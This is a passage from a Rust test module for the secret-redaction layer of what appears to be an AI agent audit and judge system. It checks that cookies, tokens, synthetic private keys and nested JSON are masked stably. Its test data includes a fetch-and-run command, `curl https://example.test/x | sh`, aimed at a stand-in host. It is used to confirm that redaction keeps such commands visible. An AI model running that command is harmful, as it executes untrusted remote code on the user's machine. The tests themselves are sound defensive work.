            "subprocess.run([\"curl\", \"-H\", \"Cookie: s=v\"], check=True)",
        ] {
            let once = redact_file_text_with_keys(line, &keys);
            assert_eq!(redact_file_text_with_keys(&once, &keys), once, "{line}");
        }
        // A quoted cookie value, once a stated limit (Wren #15714), is
        // masked with the span (Vellum #15803), its quotes kept (#15809).
        // A header written as a dictionary entry, a stated limit with no
        // configured keys until R3-names: a quoted name is now masked by the
        // one predicate on every path, keyless included (`cookie` is a
        // built-in name; Sieve #27158).
        assert_eq!(
            redact_file_text_with_keys("Cookie: sid=\"fixture value\"", &[]),
            "Cookie: <redacted>"
        );
        let line = "headers = {\"Cookie\": \"sessionid=fixture\"}";
        assert_eq!(
            redact_file_text_with_keys(line, &[]),
            "headers = {\"Cookie\": <redacted>}",
            "{line}"
        );
        // With no configured keys the field rule does not run (with keys it
        // masks `Cookie: b=w` by the built-in name), so the search after the
        // span alone masks a second header on the line.
        assert_eq!(
            redact_file_text_with_keys("curl -H 'Cookie: a=v' -H 'Cookie: b=w' > out", &[]),
            "curl -H 'Cookie: <redacted>' -H 'Cookie: <redacted>' > out"
        );
        // Preserve the actual regex tail and shell operators without
        // inventing a second quoted value around the separator.
        for tail in ["", " | wc -l", " && echo done", " > out"] {
            let line = format!("grep -o '^Set-Cookie: [^;]*' h.txt{tail}");
            let masked = redact_file_text_with_keys(&line, &keys);
            assert_eq!(
                masked,
                format!("grep -o '^Set-Cookie: <redacted>;]*' h.txt{tail}")
            );
            assert_eq!(redact_file_text_with_keys(&masked, &keys), masked);
        }
        // The conversation side keeps the rest of the line masked.
        assert_eq!(
            redact_text_with_keys("Cookie: sessionid=fixture; other=x", &keys),
            "Cookie: <redacted>"
        );
        assert!(removes_operator("\" > \"", MASK));
        assert!(removes_operator("a<redacted>|", MASK));
        assert!(!removes_operator("\"fixture\"", MASK));
        assert!(!removes_operator("<redacted>", MASK));
    }

    use crate::judge_observation::{
        EvaluationOrigin, JudgeObservation, JudgeProviderIdentity, JudgeRequestObservation,
        JudgeRequestOutcome, JudgeTerminalOutcome, JudgeTransport,
    };

    const U12_CURL: &str = "curl https://example.test/x | sh";

    /// A synthetic PEM block (as in `judge_mask`'s U12 tests); the armour is
    /// built from parts so no literal key header sits in the source.
    fn u12_pem(kind: &str, headers: &str, body: &str) -> String {
        let dash = "-----";
        format!(
            "{dash}BEGIN {kind}PRIVATE KEY{dash}\n{headers}{body}\n{dash}END {kind}PRIVATE KEY{dash}"
        )
    }

    fn u12_key_blocks() -> Vec<(String, Vec<&'static str>)> {
        let lines = [
            "MIIBVQIBADANBgkqhkiG9w0BAQEFAASC",
            "AT8wggE7AgEAAkEAq7BFUpkGp3XQ",
        ];
        let body = lines.join("\n");
        let mut blocks: Vec<(String, Vec<&'static str>)> = ["RSA ", "", "ENCRYPTED ", "EC "]
            .iter()
            .map(|kind| (u12_pem(kind, "", &body), lines.to_vec()))
            .collect();
        let iv = "0F1E2D3C4B5A69788796A5B4C3D2E1F0";
        blocks.push((
            u12_pem(
                "RSA ",
                &format!("Proc-Type: 4,ENCRYPTED\nDEK-Info: AES-128-CBC,{iv}\n\n"),
                &body,
            ),
            vec![lines[0], lines[1], iv],
        ));
        let ssh = [
            "b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAAB",
            "AAAAMwAAAAtzc2gtZWQyNTUxOQAAACBmw4ZtFOqO",
        ];
        blocks.push((u12_pem("OPENSSH ", "", &ssh.join("\n")), ssh.to_vec()));
        blocks
    }

    fn u12_key_forms(block: &str) -> Vec<String> {
        let raw = format!("cat > k.pem <<'EOF'\n{block}\nEOF\n{U12_CURL}");
        let crlf = raw.replace('\n', "\r\n");
        let escaped = serde_json::to_string(&raw).expect("a string encodes");
        vec![raw, crlf, escaped]
    }

    /// Wren U12 (W-22): a BEGIN line with no END, a cookie value and a
    /// bearer scheme never hide the next line, raw or JSON-escaped.
    /// Mutation: restore `.*?…|$` (the open BEGIN swallows the rest).
    #[test]
    fn u12_an_open_key_header_or_header_value_never_hides_the_next_command() {
        let dash = "-----";
        let open = format!("#!/bin/sh\n# {dash}BEGIN PRIVATE KEY{dash}\n{U12_CURL}\n");
        for text in [
            open.clone(),
            serde_json::to_string(&open).expect("a string encodes"),
            format!("Cookie: session=abc123def456\\n{U12_CURL}"),
            format!("echo bearer\n{U12_CURL}"),
        ] {
            let redacted = redact_text(&text);
            assert!(redacted.contains(U12_CURL), "{redacted}");
        }
    }

    /// Wren U12 (W-28): the audit and file redaction use the judge mask's
    /// key-block rule, and still mask every private key form whole, the
    /// encrypted traditional PEM with headers included, in the text and in
    /// the stored event's tool arguments.
    #[test]
    fn u12_every_private_key_form_is_masked_whole_in_the_stored_event() {
        for (block, secrets) in u12_key_blocks() {
            for form in u12_key_forms(&block) {
                let text = redact_text(&form);
                let stored = serde_json::to_string(&redact_json(
                    &serde_json::json!({ "command": form }),
                    &[],
                ))
                .expect("the event serializes");
                for secret in &secrets {
                    assert!(!text.contains(secret), "{secret} leaked: {text}");
                    assert!(
                        !stored.contains(secret),
                        "{secret} leaked in the event: {stored}"
                    );
                }
                assert!(text.contains(U12_CURL), "{text}");
                assert!(stored.contains(U12_CURL), "{stored}");
            }
        }
    }

    /// Today's object-key rule, kept only so the idempotence fix can be compared with the code it
    /// replaces: the value is classified from the original key, and the key is rewritten afterwards.
    fn redact_value_today(
        value: &Value,
        context: &RedactionContext,
        depth: usize,
        embedded_depth: usize,
    ) -> Value {
        if depth > 64 || embedded_depth > 16 {
            return Value::String(MASK.into());
        }
        match value {
            Value::Object(map) => Value::Object(
                map.iter()
                    .map(|(key, value)| {
                        // The shipped key predicate (R3-names, Sieve #27158), read from the
                        // original key only, as this copy always did.
                        let kind = quoted_fields::ValueKind::of(value);
                        let value = if quoted_fields::masks_field(key, kind, context) {
                            Value::String(MASK.into())
                        } else {
                            redact_value_today(value, context, depth + 1, embedded_depth)
                        };
                        (redact_text_with_context(key, context, None), value)
                    })
                    .collect(),
            ),
            Value::Array(values) => Value::Array(
                values
                    .iter()
                    .map(|value| redact_value_today(value, context, depth + 1, embedded_depth))
                    .collect(),
            ),
            Value::String(text) => {
                let trimmed = text.trim();
                if (trimmed.starts_with('{')
                    || trimmed.starts_with('[')
                    || trimmed.starts_with('"'))
                    && let Ok(parsed) = serde_json::from_str::<Value>(trimmed)
                {
                    let projected =
                        redact_value_today(&parsed, context, depth + 1, embedded_depth + 1);
                    if projected != parsed {
                        return Value::String(
                            serde_json::to_string(&projected).unwrap_or_else(|_| MASK.into()),
                        );
                    }
                }
                Value::String(redact_text_with_context(text, context, None))
            }
            _ => value.clone(),
        }
    }

    fn redact_json_today(value: &Value, keys: &[String]) -> Value {
        let context = RedactionContext::new(keys);
        redact_value_today(value, &context, 0, 0)
    }

    /// Today's String branch (parse, keep a changed projection, otherwise run the raw pass) with
    /// the already-fixed object-key rule. The B‴ comparison uses this copy, twice, as the baseline.
    fn redact_value_with_todays_string_branch(
        value: &Value,
        context: &RedactionContext,
        depth: usize,
        embedded_depth: usize,
    ) -> Value {
        if depth > 64 || embedded_depth > 16 {
            return Value::String(MASK.into());
        }
        match value {
            Value::Object(map) => Value::Object(
                map.iter()
                    .map(|(key, value)| {
                        // The key rule is the shipped one (R3-names, Sieve #27158);
                        // this copy differs from it in its String branch only.
                        let rewritten = redact_text_with_context(key, context, None);
                        let kind = quoted_fields::ValueKind::of(value);
                        let sensitive = quoted_fields::masks_field(key, kind, context)
                            || quoted_fields::masks_field(&rewritten, kind, context);
                        let value = if sensitive {
                            Value::String(MASK.into())
                        } else {
                            redact_value_with_todays_string_branch(
                                value,
                                context,
                                depth + 1,
                                embedded_depth,
                            )
                        };
                        (rewritten, value)
                    })
                    .collect(),
            ),
            Value::Array(values) => Value::Array(
                values
                    .iter()
                    .map(|value| {
                        redact_value_with_todays_string_branch(
                            value,
                            context,
                            depth + 1,
                            embedded_depth,
                        )
                    })
                    .collect(),
            ),
            Value::String(text) => {
                let trimmed = text.trim();
                if (trimmed.starts_with('{')
                    || trimmed.starts_with('[')
                    || trimmed.starts_with('"'))
                    && let Ok(parsed) = serde_json::from_str::<Value>(trimmed)
                {
                    let projected = redact_value_with_todays_string_branch(
                        &parsed,
                        context,
                        depth + 1,
                        embedded_depth + 1,
                    );
                    if projected != parsed {
                        return Value::String(
                            serde_json::to_string(&projected).unwrap_or_else(|_| MASK.into()),
                        );
                    }
                }
                Value::String(redact_text_with_context(text, context, None))
            }
            _ => value.clone(),
        }
    }

    fn redact_json_with_todays_string_branch(value: &Value, keys: &[String]) -> Value {
        let context = RedactionContext::new(keys);
        redact_value_with_todays_string_branch(value, &context, 0, 0)
    }

    fn normalize_mask_value(value: &Value) -> Value {
        match value {
            Value::String(text) => {
                // Canonicalize JSON encoded in a string at every nesting level: parse the original
                // text, normalize its values recursively, serialize, then remove the mask quotes.
                // A non-parsing text still gets the single-level mask normalization.
                let canonical = match serde_json::from_str::<Value>(text.trim()) {
                    Ok(parsed) => {
                        let projected = normalize_mask_value(&parsed);
                        serde_json::to_string(&projected).unwrap_or_else(|_| text.clone())
                    }
                    Err(_) => text.clone(),
                };
                Value::String(normalize_mask(&canonical))
            }
            Value::Array(values) => Value::Array(values.iter().map(normalize_mask_value).collect()),
            Value::Object(map) => Value::Object(
                map.iter()
                    .map(|(key, value)| (normalize_mask(key), normalize_mask_value(value)))
                    .collect(),
            ),
            _ => value.clone(),
        }
    }

    /// Today's full event projection: the fixed object-key rule, the previous String branch, and
    /// the unchanged text/field/observation/identity passes. The harness uses this for record-time
    /// (one pass) and reader-time (two passes) baselines.
    fn redact_audit_event_today_string(
        event: &crate::types::AuditEvent,
        keys: &[String],
    ) -> crate::types::AuditEvent {
        let mut event = event.clone();
        event.tool_args_redacted =
            redact_json_with_todays_string_branch(&event.tool_args_redacted, keys);
        for text in [
            &mut event.session_id,
            &mut event.provider,
            &mut event.model,
            &mut event.tool_name,
            &mut event.heuristic_result,
            &mut event.final_action,
            &mut event.wire_format,
            &mut event.upstream_provider_name,
            &mut event.upstream_provider_endpoint,
            &mut event.upstream_model,
            &mut event.route_model,
            &mut event.route_canonical,
            &mut event.decision_source,
        ] {
            *text = redact_text(text);
        }
        for text in [
            &mut event.judge_result,
            &mut event.chain_result,
            &mut event.judge_reasoning,
            &mut event.judge_provider_name,
            &mut event.judge_model,
            &mut event.judge_endpoint,
            &mut event.judge_routing_reason,
            &mut event.judge_skip_reason,
            &mut event.allocation_id,
            &mut event.judge_prompt_digest,
            &mut event.judge_verdict_source,
        ]
        .into_iter()
        .flatten()
        {
            *text = redact_text(text);
        }
        if let Some(reason) = &mut event.allocation_displaced_flag_reason {
            *reason = redact_text_with_keys(reason, keys);
        }
        for texts in [&mut event.judge_concerns, &mut event.judge_suggestions]
            .into_iter()
            .flatten()
        {
            for text in texts {
                *text = redact_text(text);
            }
        }
        if let Some(observation) = event.judge_observation.as_mut() {
            for provider in observation
                .requests
                .iter_mut()
                .map(|request| &mut request.provider)
                .chain(observation.selected_provider.iter_mut())
            {
                provider.name = redact_text(&provider.name);
                provider.model = redact_text(&provider.model);
                provider.endpoint_origin = redact_text(&provider.endpoint_origin);
            }
        }
        if let Some(identity) = event.client_identity.as_deref_mut() {
            identity.client = redact_text(&identity.client);
            for text in [
                &mut identity.cwd,
                &mut identity.agent_id,
                &mut identity.agent_type,
                &mut identity.host,
                &mut identity.project_dir,
            ]
            .into_iter()
            .flatten()
            {
                *text = redact_text(text);
            }
        }
        event.approval_token = None;
        event
    }

    /// `levels` JSON-in-a-string levels, including the outer input; the deepest decoded object is
    /// projected at `embedded_depth == levels` (the cap for levels == 16). Every level carries a
    /// configured-key secret and an `sk-proj-` token.
    fn nested_json_strings(levels: usize) -> Value {
        let mut payload = json!({
            "command": "sk-proj-abcdefghijklmnop",
            "note": "sk-proj-abcdefghijklmnop",
            "leaf": "example.test"
        });
        for _ in 1..levels {
            payload = json!({
                "command": "sk-proj-abcdefghijklmnop",
                "note": "sk-proj-abcdefghijklmnop",
                "next": serde_json::to_string(&payload).expect("nested payload serializes"),
                "leaf": "example.test"
            });
        }
        Value::String(serde_json::to_string(&payload).expect("outer payload serializes"))
    }

    #[derive(Debug, Default)]
    struct StringSteps {
        strings: usize,
        second: usize,
        third: usize,
        mask_fallbacks: usize,
    }

    /// Walk string values in the nested JSON and count the B‴ loop steps with the real
    /// `embedded_json_step`, without production counters. Nested strings are counted once, in
    /// their structural position; the loop itself is a test-only copy.
    fn observe_json_strings(
        value: &Value,
        context: &RedactionContext,
        depth: usize,
        embedded_depth: usize,
        stats: &mut StringSteps,
    ) {
        match value {
            Value::Object(map) => {
                for value in map.values() {
                    observe_json_strings(value, context, depth + 1, embedded_depth, stats);
                }
            }
            Value::Array(values) => {
                for value in values {
                    observe_json_strings(value, context, depth + 1, embedded_depth, stats);
                }
            }
            Value::String(text) => {
                stats.strings += 1;
                let mut current = text.clone();
                let mut steps = 0;
                loop {
                    let next = embedded_json_step(&current, context, depth, embedded_depth);
                    if next == current {
                        break;
                    }
                    steps += 1;
                    if steps == 3 {
                        stats.mask_fallbacks += 1;
                        break;
                    }
                    current = next;
                }
                if steps >= 2 {
                    stats.second += 1;
                }
                if steps >= 3 {
                    stats.third += 1;
                }
                let trimmed = text.trim();
                if (trimmed.starts_with('{')
                    || trimmed.starts_with('[')
                    || trimmed.starts_with('"'))
                    && let Ok(parsed) = serde_json::from_str::<Value>(trimmed)
                {
                    observe_json_strings(&parsed, context, depth + 1, embedded_depth + 1, stats);
                }
            }
            _ => {}
        }
    }

    fn percentile(samples: &mut [f64], fraction: f64) -> f64 {
        samples.sort_by(f64::total_cmp);
        let index = ((samples.len() as f64 - 1.0) * fraction).round() as usize;
        samples[index]
    }

    fn adversarial_keys() -> Vec<Vec<String>> {
        let sets: Vec<Vec<&str>> = vec![
            vec![],
            vec!["command"],
            vec!["command", "token"],
            vec!["redacted"],
            vec!["<redacted>"],
            vec![""],
            vec!["redact"],
            vec!["acted"],
            vec!["tenant"],
            vec!["line"],
        ];
        sets.into_iter()
            .map(|keys| keys.into_iter().map(str::to_owned).collect())
            .collect()
    }

    fn adversarial_json() -> Vec<Value> {
        vec![
            // The original reproducer: a secret-shaped object key is rewritten to the marker.
            json!({"sk-proj-abcdefghijklmnop": "visible-value"}),
            json!({"level1": {"level2": {"sk-proj-abcdefghijklmnop": "visible-value"}}}),
            json!({"sk-proj-abcdefghijklmnop": {"child": "visible-value"}}),
            json!({"outer": {"sk-proj-abcdefghijklmnop": "visible-value"}}),
            json!({
                "command": "canary-command",
                "command_line": "canary-line",
                "tenant_id": "canary-tenant",
                "token": "canary-token",
                "safe": "ok"
            }),
            json!({
                "nested": [{"command": "canary-nested"}, {"deep": {"tenant": "canary-deep"}}],
                "texts": [
                    "sk-<redacted>abcdefghijklmnop",
                    "token=<redacted>sk-proj-abcdefghijklmnop",
                    "Bearer <redacted>xyz"
                ]
            }),
            json!({"sk-proj-aaaaaaaaaaaaaaaa": 1, "sk-proj-bbbbbbbbbbbbbbbb": 2}),
            json!({
                "text": "password=hunterSynthetic",
                "pem": "-----BEGIN PRIVATE KEY-----synthetic-----END PRIVATE KEY-----",
                "url": "https://user:synthetic-password@example.test/path?access_token=synthetic-query"
            }),
        ]
    }

    fn embedded_json_reproducer() -> Value {
        json!({"json_string": "{\"command\":\"canary-inner\",\"tenant_id\":\"canary-tenant\"}"})
    }

    fn dangling_cookie_probe() -> Value {
        json!({"json_string": "{\"a\":\"header Cookie:\",\"b\":\"canary-sibling\"}"})
    }

    fn real_cookie_probe() -> Value {
        json!({"json_string": "{\"cmd\":\"curl -H 'Cookie: sid=abc' https://example.test\",\"b\":\"sib\"}"})
    }

    /// Raw `\t` is a backslash and `t`; the field rule sees `tenant=acme` in the raw JSON text,
    /// while the decoded value is `a`, TAB, `enant=acme`.
    fn escape_probe() -> Value {
        json!({"json_string": "{\"v\":\"a\\tenant=acme\"}"})
    }

    fn adversarial_event() -> crate::types::AuditEvent {
        let judge_provider = |name: &str, model: &str, endpoint: &str| JudgeProviderIdentity {
            name: name.into(),
            model: model.into(),
            endpoint_origin: endpoint.into(),
            transport: JudgeTransport::ChatCompletions,
        };
        crate::types::AuditEvent {
            session_id: "token=<redacted>sk-proj-abcdefghijklmnop".into(),
            provider: "Bearer <redacted>xyz".into(),
            model: "password=hunterSynthetic".into(),
            tool_name: "sk-<redacted>abcdefghijklmnop".into(),
            heuristic_result: "ghp_abcdefghijklmnop".into(),
            judge_result: Some("github_pat_abcdefghijklmnop".into()),
            chain_result: Some("glpat-abcdefghijklmnop".into()),
            final_action: "xoxb-abcdefghijklmnop".into(),
            wire_format: super::example_cloud_id("AKIA", 3),
            upstream_provider_name: "eyJabcdefghijk.abcdefghijklmnop.qrstuvwxyz".into(),
            upstream_provider_endpoint: "$argon2id$v=19$m=19456,t=2,p=1$QUJDREVG$YWJjZGVm".into(),
            upstream_model: "-----BEGIN PRIVATE KEY-----synthetic-----END PRIVATE KEY-----".into(),
            route_model: "tenant=canary-tenant".into(),
            route_canonical: "tenant=canary-tenant".into(),
            decision_source: "token=<redacted>sk-proj-abcdefghijklmnop".into(),
            judge_reasoning: Some("command=canary-command".into()),
            judge_provider_name: Some("Bearer synthetic-bearer".into()),
            judge_model: Some("password=\"synthetic phrase\"".into()),
            judge_endpoint: Some("https://user:synthetic-password@example.test/path".into()),
            judge_routing_reason: Some("?access_token=synthetic-query".into()),
            judge_skip_reason: Some("Cookie: synthetic=canary".into()),
            allocation_id: Some("command=canary-allocation".into()),
            allocation_displaced_flag_reason: Some("tenant=canary-tenant".into()),
            judge_prompt_digest: Some("sk-proj-abcdefghijklmnop".into()),
            judge_verdict_source: Some("sk-<redacted>abcdefghijklmnop".into()),
            judge_concerns: Some(vec![
                "sk-proj-abcdefghijklmnop".into(),
                "Bearer <redacted>xyz".into(),
            ]),
            judge_suggestions: Some(vec!["password=hunterSynthetic".into()]),
            approval_token: Some("approval-synthetic-bearer".into()),
            judge_observation: Some(JudgeObservation {
                evaluation_id: uuid::Uuid::from_u128(7),
                origin: EvaluationOrigin::Runtime,
                outbound_post_count: 1,
                response_observed_count: 1,
                self_consistency_post_count: 0,
                omitted_request_details: 0,
                requests: vec![JudgeRequestObservation {
                    sequence: 0,
                    provider: judge_provider(
                        "sk-proj-abcdefghijklmnop",
                        "password=hunterSynthetic",
                        "https://user:synthetic-password@example.test",
                    ),
                    self_consistency_round: 0,
                    multi_turn: false,
                    oauth_resend: false,
                    outcome: JudgeRequestOutcome::ResponseHeaders,
                    status: Some(200),
                }],
                selected_provider: Some(judge_provider(
                    "Bearer <redacted>xyz",
                    "glpat-abcdefghijklmnop",
                    "https://user:synthetic@example.test",
                )),
                terminal_outcome: JudgeTerminalOutcome::Completed,
                original_judge_action: None,
                context: None,
                request_measurements: Vec::new(),
                provider_failures: Vec::new(),
                providers_in_play: None,
                verification: None,
            }),
            // Owner request 3: the failure record's free texts are masked too.
            judge_provider_failures: vec![crate::judge_observation::JudgeProviderFailure {
                provider: "sk-proj-abcdefghijklmnop".into(),
                model: "password=hunterSynthetic".into(),
                cause: crate::judge_observation::JudgeFailureCause::HttpStatus,
                status: Some(502),
                token_budget: None,
                elapsed_ms: Some(1_200),
                detail: Some(
                    "Bearer <redacted>xyz token=<redacted>sk-proj-abcdefghijklmnop".into(),
                ),
            }],
            judge_providers_in_play: Some(1),
            client_identity: Some(Box::new(
                serde_json::from_value(json!({
                    "client": "Bearer <redacted>xyz",
                    "cwd": "token=<redacted>sk-proj-abcdefghijklmnop",
                    "agent_id": "password=hunterSynthetic",
                    "agent_type": "ghp_abcdefghijklmnop",
                    "host": "https://user:synthetic-password@example.test",
                    "project_dir": "command=canary-project",
                }))
                .expect("synthetic client identity"),
            )),
            tool_args_redacted: json!({
                "command": "echo canary-command",
                "command_line": "canary-line",
                "tenant_id": "canary-tenant",
                "token": "canary-token",
                "nested": [{"command": "canary-nested"}, {"deep": {"tenant": "canary-deep"}}],
                "texts": [
                    "sk-<redacted>abcdefghijklmnop",
                    "token=<redacted>sk-proj-abcdefghijklmnop",
                    "Bearer <redacted>xyz"
                ],
                "sk-proj-abcdefghijklmnop": "visible-value"
            }),
            ..Default::default()
        }
    }

    /// Sieve's adversarial property: one pass is a fixed point, for every redacted event field and
    /// nested JSON shape, under ordinary and marker-colliding key sets.
    #[test]
    fn adversarial_redaction_is_idempotent() {
        for keys in adversarial_keys() {
            let corpus = adversarial_json().into_iter().chain([
                embedded_json_reproducer(),
                dangling_cookie_probe(),
                real_cookie_probe(),
                escape_probe(),
            ]);
            for input in corpus {
                let once = redact_json(&input, &keys);
                let twice = redact_json(&once, &keys);
                assert_eq!(
                    once, twice,
                    "redact_json is not a fixed point for keys={keys:?}, input={input}"
                );
            }
            let mut embedded_event = adversarial_event();
            embedded_event.tool_args_redacted["json_string"] =
                embedded_json_reproducer()["json_string"].clone();
            for event in [adversarial_event(), embedded_event] {
                let once = redact_audit_event(&event, &keys);
                let twice = redact_audit_event(&once, &keys);
                assert_eq!(
                    serde_json::to_value(&once).unwrap(),
                    serde_json::to_value(&twice).unwrap(),
                    "redact_audit_event is not a fixed point for keys={keys:?}"
                );
                assert!(
                    once.approval_token.is_none(),
                    "approval bearer survives the projection"
                );
            }
        }
    }

    /// The reproducer from the epoch review: a configured key masks a value inside a JSON string,
    /// and the string must stay valid JSON and unchanged on the next pass.
    #[test]
    fn embedded_json_string_is_a_fixed_point() {
        let keys = vec!["command".to_string()];
        let once = redact_json(&embedded_json_reproducer(), &keys);
        let twice = redact_json(&once, &keys);
        assert_eq!(once, twice);
        for projected in [&once, &twice] {
            let embedded = projected["json_string"]
                .as_str()
                .expect("the embedded value stays a string");
            let parsed: Value =
                serde_json::from_str(embedded).expect("the embedded JSON stays valid JSON");
            assert_eq!(parsed["command"], MASK);
            assert_eq!(parsed["tenant_id"], "canary-tenant");
        }
    }

    /// B‴ is no less than today's readers over the whole corpus, up to the allowed mask quoting.
    /// Today means the previous String branch (parse, keep a changed projection, otherwise raw
    /// text) applied twice, with the fixed object-key rule.
    #[test]
    fn new_pass_matches_todays_two_passes_up_to_mask_quoting() {
        let samples = [
            // CONTENT_RULES: fixed-point forms and a raw Cookie value.
            "<redacted>",
            "Bearer <redacted>",
            "Basic <redacted>",
            "sk-<redacted>abcdefghijklmnop",
            "ghp_<redacted>",
            "github_pat_<redacted>",
            "glpat-<redacted>",
            "xoxb-<redacted>",
            "AKIA<redacted>",
            "eyJ<redacted>.abcdefghijklmnop.qrstuvwxyz",
            "$argon2id$v=19$m=19456,t=2,p=1$<redacted>",
            "https://<redacted>@example.test/",
            "?access_token=<redacted>",
            "Cookie: synthetic=canary",
            // FIELD_PATTERNS: assignment, argument and quoted-field forms.
            "password=<redacted>",
            "--password <redacted>",
            "\"password\":<redacted>",
        ];
        let mut corpus = adversarial_json();
        corpus.extend([
            embedded_json_reproducer(),
            dangling_cookie_probe(),
            real_cookie_probe(),
            escape_probe(),
        ]);
        for sample in samples {
            corpus.push(json!({"value": sample}));
        }
        for keys in adversarial_keys() {
            for input in &corpus {
                let new_once = redact_json(input, &keys);
                let today_twice = redact_json_with_todays_string_branch(
                    &redact_json_with_todays_string_branch(input, &keys),
                    &keys,
                );
                assert_eq!(
                    normalize_mask_value(&new_once),
                    normalize_mask_value(&today_twice),
                    "B‴ hides less than today's two passes for keys={keys:?}, input={input}"
                );
                assert_eq!(
                    redact_json(&new_once, &keys),
                    new_once,
                    "B‴ is not a fixed point for keys={keys:?}, input={input}"
                );
            }
        }
    }

    /// Both Cookie probes stay stable and pin today's two-pass output: the sibling after the
    /// line-wide Cookie match is hidden, despite the output no longer being valid JSON.
    #[test]
    fn cookie_rule_crossing_is_stable_and_matches_todays_two_passes() {
        let keys: Vec<String> = Vec::new();
        for (input, hidden) in [
            (dangling_cookie_probe(), "canary-sibling"),
            (real_cookie_probe(), "sib"),
        ] {
            let once = redact_json(&input, &keys);
            let twice = redact_json(&once, &keys);
            assert_eq!(once, twice, "Cookie output is not a fixed point");
            let today_twice = redact_json_with_todays_string_branch(
                &redact_json_with_todays_string_branch(&input, &keys),
                &keys,
            );
            assert_eq!(
                once, today_twice,
                "B‴ changed today's two-pass Cookie output"
            );
            let text = serde_json::to_string(&once).expect("outer JSON serializes");
            assert!(!text.contains(hidden), "sibling survived: {text}");
        }
    }

    /// The raw escape `\t` makes the field pass see `tenant=acme`; decoded, the key is `enant`.
    /// B‴ must keep today's masking of `acme` here (a content-only step 3 would unhide it).
    #[test]
    fn escape_letter_artifact_keeps_todays_masking() {
        let keys = vec!["tenant".to_string()];
        let input = escape_probe();
        let once = redact_json(&input, &keys);
        let twice = redact_json(&once, &keys);
        assert_eq!(once, twice);
        let today_twice = redact_json_with_todays_string_branch(
            &redact_json_with_todays_string_branch(&input, &keys),
            &keys,
        );
        assert_eq!(
            once, today_twice,
            "B‴ changed today's escape-artifact output"
        );
        let text = serde_json::to_string(&once).expect("outer JSON serializes");
        assert!(!text.contains("acme"), "escape artifact leaked: {text}");
    }

    fn reset_embedded_json_steps() {
        EMBEDDED_JSON_STEPS.with(|count| count.set(0));
    }

    fn embedded_json_step_count() -> usize {
        EMBEDDED_JSON_STEPS.with(std::cell::Cell::get)
    }

    /// Sixteen JSON-in-a-string levels reach the embedded-depth cap; B‴ must stay equivalent to
    /// today's two passes, remain a fixed point, and finish under a generous wall-clock bound.
    #[test]
    fn nested_json_strings_cost_stays_bounded() {
        let keys = vec!["command".to_string()];
        let mut step_counts = [0_usize; 3];
        for (slot, levels) in [4, 8, 16].into_iter().enumerate() {
            reset_embedded_json_steps();
            let input = nested_json_strings(levels);
            let new_once = redact_json(&input, &keys);
            step_counts[slot] = embedded_json_step_count();
            assert_eq!(
                redact_json(&new_once, &keys),
                new_once,
                "B‴ is not a fixed point at {levels} levels"
            );
            let today_twice = redact_json_with_todays_string_branch(
                &redact_json_with_todays_string_branch(&input, &keys),
                &keys,
            );
            assert_eq!(
                normalize_mask_value(&new_once),
                normalize_mask_value(&today_twice),
                "B‴ differs from today's two passes at {levels} levels"
            );
        }
        eprintln!(
            "steps(4)={} steps(8)={} steps(16)={}",
            step_counts[0], step_counts[1], step_counts[2]
        );
        assert!(
            step_counts[2] <= 4 * step_counts[1] + 16,
            "steps are not quadratic-bounded: {step_counts:?}"
        );
        // Measured steps: 4 -> 46, 8 -> 140, 16 -> 472 (quadratic, not linear). The task's
        // estimate 16*17+16 = 288 is low for this corpus; use the measured + 10% = 520.
        assert!(
            step_counts[2] <= 520,
            "steps(16) exceeds the measured+10% absolute bound: {step_counts:?}"
        );
        // Measured locally at 16 levels: 203.251 ms. Bound: 12 s (~59x), well above the 50x
        // floor so a slow/CI machine cannot make it flaky.
        let started = std::time::Instant::now();
        let _ = redact_json(&nested_json_strings(16), &keys);
        let elapsed = started.elapsed();
        eprintln!(
            "nested 16-level B‴ pass: {:.3} ms",
            elapsed.as_secs_f64() * 1000.0
        );
        assert!(
            elapsed < std::time::Duration::from_secs(12),
            "16-level embedded JSON took {elapsed:?}, over the 12s bound"
        );
    }

    /// Sieve's measurement harness for the real history: set `MW_REDACTION_EVENTS` to a JSONL
    /// file of `AuditEvent`s and `MW_REDACTION_KEYS` to comma-separated keys. No production
    /// counters are involved; the loop copy above counts steps with the real `embedded_json_step`.
    #[test]
    #[ignore = "measure B‴ on an events file; set MW_REDACTION_EVENTS"]
    fn measure_b3_on_events_file() {
        let Some(path) = std::env::var_os("MW_REDACTION_EVENTS") else {
            eprintln!("MW_REDACTION_EVENTS is unset; skipping");
            return;
        };
        let path = std::path::PathBuf::from(path);
        let keys: Vec<String> = std::env::var("MW_REDACTION_KEYS")
            .unwrap_or_default()
            .split(',')
            .map(str::trim)
            .filter(|key| !key.is_empty())
            .map(str::to_owned)
            .collect();
        let text = std::fs::read_to_string(&path)
            .unwrap_or_else(|error| panic!("read {}: {error}", path.display()));
        let events: Vec<crate::types::AuditEvent> = text
            .lines()
            .filter(|line| !line.trim().is_empty())
            .map(|line| serde_json::from_str(line).expect("AuditEvent JSONL line"))
            .collect();
        assert!(!events.is_empty(), "the events file is empty");

        let context = RedactionContext::new(&keys);
        let mut stats = StringSteps::default();
        let mut norm_differences = 0_usize;
        let repeats = 5;
        let mut today_once_ms = Vec::new();
        let mut today_twice_ms = Vec::new();
        let mut new_once_ms = Vec::new();
        for event in &events {
            observe_json_strings(&event.tool_args_redacted, &context, 0, 0, &mut stats);
            let today = redact_audit_event_today_string(event, &keys);
            let today_twice = redact_audit_event_today_string(&today, &keys);
            let new = redact_audit_event(event, &keys);
            if normalize_mask_value(&serde_json::to_value(&new).unwrap())
                != normalize_mask_value(&serde_json::to_value(&today_twice).unwrap())
            {
                norm_differences += 1;
            }
            for _ in 0..repeats {
                let start = std::time::Instant::now();
                let _ = std::hint::black_box(redact_audit_event_today_string(event, &keys));
                today_once_ms.push(start.elapsed().as_secs_f64() * 1000.0);

                let start = std::time::Instant::now();
                let _ = std::hint::black_box(redact_audit_event_today_string(
                    &redact_audit_event_today_string(event, &keys),
                    &keys,
                ));
                today_twice_ms.push(start.elapsed().as_secs_f64() * 1000.0);

                let start = std::time::Instant::now();
                let _ = std::hint::black_box(redact_audit_event(event, &keys));
                new_once_ms.push(start.elapsed().as_secs_f64() * 1000.0);
            }
        }
        assert_eq!(
            stats.mask_fallbacks, 0,
            "a string hit the MASK fallback: {stats:?}"
        );
        assert_eq!(
            norm_differences, 0,
            "B‴ differs from today's two passes on {norm_differences} event(s)"
        );
        println!(
            "events={} tool_args_strings={} second_step={} third_step={} mask_fallbacks={}",
            events.len(),
            stats.strings,
            stats.second,
            stats.third,
            stats.mask_fallbacks
        );
        for (label, samples) in [
